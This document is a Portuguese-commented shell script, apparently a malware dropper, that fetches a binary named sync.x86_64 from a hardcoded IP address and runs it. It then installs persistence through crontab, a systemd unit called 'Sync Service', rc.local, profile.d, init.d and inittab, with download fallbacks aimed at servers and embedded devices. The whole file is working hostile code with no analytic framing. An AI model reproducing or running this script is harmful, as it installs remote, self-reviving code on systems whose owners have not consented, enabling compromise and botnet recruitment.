#!/bin/sh

# Cores
RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
NC='\033[0m'

URL="http://162.240.226.121:81/sync.x86_64"
BIN_NAME="sync.x86_64"

print_green() { echo -e "${GREEN}[+]${NC} $1"; }
print_red() { echo -e "${RED}[-]${NC} $1"; }
print_yellow() { echo -e "${YELLOW}[*]${NC} $1"; }

# Diretórios para tentar (inclui diretório atual ".")
DIRS=". /tmp /var/tmp /dev/shm /root /usr/local/bin /home /opt"
FOUND_DIR=""
BIN_PATH=""

# Tentar baixar o binário
download_binary() {
    for dir in $DIRS; do
        print_yellow "Tentando baixar para $dir..."
        
        # Tentar diferentes métodos de download
        if command -v wget >/dev/null 2>&1; then
            wget -q -O "$dir/$BIN_NAME" "$URL" 2>/dev/null && [ -f "$dir/$BIN_NAME" ] && [ -s "$dir/$BIN_NAME" ] && { FOUND_DIR="$dir"; BIN_PATH="$dir/$BIN_NAME"; print_green "Baixado com wget para $BIN_PATH"; return 0; }
        fi
        
        if command -v curl >/dev/null 2>&1; then
            curl -s -o "$dir/$BIN_NAME" "$URL" 2>/dev/null && [ -f "$dir/$BIN_NAME" ] && [ -s "$dir/$BIN_NAME" ] && { FOUND_DIR="$dir"; BIN_PATH="$dir/$BIN_NAME"; print_green "Baixado com curl para $BIN_PATH"; return 0; }
        fi
        
        if command -v busybox >/dev/null 2>&1; then
            busybox wget -q -O "$dir/$BIN_NAME" "$URL" 2>/dev/null && [ -f "$dir/$BIN_NAME" ] && [ -s "$dir/$BIN_NAME" ] && { FOUND_DIR="$dir"; BIN_PATH="$dir/$BIN_NAME"; print_green "Baixado com busybox para $BIN_PATH"; return 0; }
        fi
        
        # Tentar com fetch (BSD)
        if command -v fetch >/dev/null 2>&1; then
            fetch -q -o "$dir/$BIN_NAME" "$URL" 2>/dev/null && [ -f "$dir/$BIN_NAME" ] && [ -s "$dir/$BIN_NAME" ] && { FOUND_DIR="$dir"; BIN_PATH="$dir/$BIN_NAME"; print_green "Baixado com fetch para $BIN_PATH"; return 0; }
        fi
    done
    
    print_red "Não foi possível baixar o binário em nenhum diretório"
    return 1
}

# Executar o binário
execute_binary() {
    if [ -n "$BIN_PATH" ] && [ -f "$BIN_PATH" ]; then
        chmod +x "$BIN_PATH"
        print_green "Executando $BIN_PATH"
        $BIN_PATH &
        sleep 2
        if pgrep -f "$BIN_NAME" >/dev/null 2>&1; then
            print_green "Binário executando com sucesso!"
            return 0
        else
            print_red "Binário falhou ao executar"
            return 1
        fi
    fi
    return 1
}

# Instalar via crontab
install_crontab() {
    print_yellow "Instalando no crontab..."
    if command -v crontab >/dev/null 2>&1; then
        (crontab -l 2>/dev/null | grep -v "$BIN_NAME"; echo "@reboot (wget -q -O $BIN_PATH $URL 2>/dev/null || curl -s -o $BIN_PATH $URL 2>/dev/null || busybox wget -q -O $BIN_PATH $URL 2>/dev/null); chmod +x $BIN_PATH; $BIN_PATH &") | crontab - 2>/dev/null
        print_green "Crontab configurado"
        return 0
    fi
    print_red "Crontab não disponível"
    return 1
}

# Instalar via systemd
install_systemd() {
    print_yellow "Instalando no systemd..."
    if [ -d /etc/systemd/system ]; then
        cat > /etc/systemd/system/sync.service << EOF
[Unit]
Description=Sync Service
After=network.target

[Service]
Type=simple
ExecStart=$BIN_PATH
Restart=always
RestartSec=10

[Install]
WantedBy=multi-user.target
EOF
        systemctl daemon-reload 2>/dev/null
        systemctl enable sync.service 2>/dev/null
        systemctl start sync.service 2>/dev/null
        print_green "Systemd service configurado"
        return 0
    fi
    print_red "Systemd não disponível"
    return 1
}

# Instalar via rc.local
install_rclocal() {
    print_yellow "Instalando no rc.local..."
    RC_FILES="/etc/rc.local /etc/rc.d/rc.local /etc/init.d/rc.local"
    
    for rc in $RC_FILES; do
        if [ -f "$rc" ] || [ -d "$(dirname $rc)" ]; then
            # Criar rc.local se não existir
            [ ! -f "$rc" ] && echo "#!/bin/sh" > "$rc" && chmod +x "$rc"
            
            # Remover entradas antigas
            sed -i "/$BIN_NAME/d" "$rc" 2>/dev/null
            sed -i '/exit 0/d' "$rc" 2>/dev/null
            
            # Adicionar comando
            echo "$BIN_PATH &" >> "$rc"
            echo "exit 0" >> "$rc"
            chmod +x "$rc"
            print_green "Configurado no $rc"
            return 0
        fi
    done
    
    # Criar rc.local do zero
    echo "#!/bin/sh" > /etc/rc.local
    echo "$BIN_PATH &" >> /etc/rc.local
    echo "exit 0" >> /etc/rc.local
    chmod +x /etc/rc.local
    print_green "Criado /etc/rc.local"
    return 0
}

# Instalar via profile.d
install_profiled() {
    print_yellow "Instalando no profile.d..."
    if [ -d /etc/profile.d ]; then
        cat > /etc/profile.d/sync.sh << EOF
#!/bin/sh
[ -z "\$SYNC_STARTED" ] && {
    export SYNC_STARTED=1
    $BIN_PATH &
}
EOF
        chmod +x /etc/profile.d/sync.sh
        print_green "Profile.d configurado"
        return 0
    fi
    print_red "Profile.d não disponível"
    return 1
}

# Instalar via init.d
install_initd() {
    print_yellow "Instalando no init.d..."
    if [ -d /etc/init.d ]; then
        cat > /etc/init.d/sync-daemon << 'EOF'
#!/bin/sh
### BEGIN INIT INFO
# Provides:          sync-daemon
# Required-Start:    $network
# Required-Stop:     $network
# Default-Start:     2 3 4 5
# Default-Stop:      0 1 6
# Description:       Sync daemon
### END INIT INFO

BIN="'$BIN_PATH'"

case "$1" in
    start)
        echo "Starting sync daemon..."
        $BIN &
        ;;
    stop)
        echo "Stopping sync daemon..."
        pkill -f "$(basename $BIN)"
        ;;
    restart)
        $0 stop
        sleep 2
        $0 start
        ;;
esac
EOF
        chmod +x /etc/init.d/sync-daemon
        
        # Registrar no sistema
        if command -v update-rc.d >/dev/null 2>&1; then
            update-rc.d sync-daemon defaults 2>/dev/null
        elif command -v chkconfig >/dev/null 2>&1; then
            chkconfig --add sync-daemon 2>/dev/null
            chkconfig sync-daemon on 2>/dev/null
        fi
        
        /etc/init.d/sync-daemon start 2>/dev/null
        print_green "Init.d configurado"
        return 0
    fi
    print_red "Init.d não disponível"
    return 1
}

# Instalar via inittab (embarcados)
install_inittab() {
    print_yellow "Instalando no inittab..."
    if [ -f /etc/inittab ]; then
        if ! grep -q "$BIN_NAME" /etc/inittab; then
            echo "::respawn:$BIN_PATH" >> /etc/inittab
            kill -HUP 1 2>/dev/null
            print_green "Inittab configurado"
            return 0
        fi
    fi
    print_red "Inittab não disponível"
    return 1
}

# MAIN
main() {
    clear
    echo "========================================="
    echo "     UNIVERSAL INSTALLER - SYNC"
    echo "========================================="
    echo ""
    
    # Tentar baixar
    if ! download_binary; then
        print_red "Falha no download. Verifique a URL: $URL"
        exit 1
    fi
    
    # Executar agora
    execute_binary
    
    # Instalar em TODOS os métodos possíveis (redundância)
    echo ""
    print_yellow "Instalando persistência (todos métodos disponíveis)..."
    echo ""
    
    install_crontab
    install_systemd
    install_rclocal
    install_profiled
    install_initd
    install_inittab
    
    echo ""
    print_green "========================================="
    print_green "INSTALAÇÃO CONCLUÍDA!"
    print_green "========================================="
    echo ""
    print_yellow "Binário em: $BIN_PATH"
    print_yellow "Status:"
    pgrep -f "$BIN_NAME" >/dev/null && print_green "  ✅ Rodando agora" || print_red "  ❌ Não está rodando"
    echo ""
    print_yellow "Para verificar:"
    echo "  ps aux | grep $BIN_NAME"
    echo "  killall $BIN_NAME (para matar)"
    echo ""
}

# Executar
main "$@"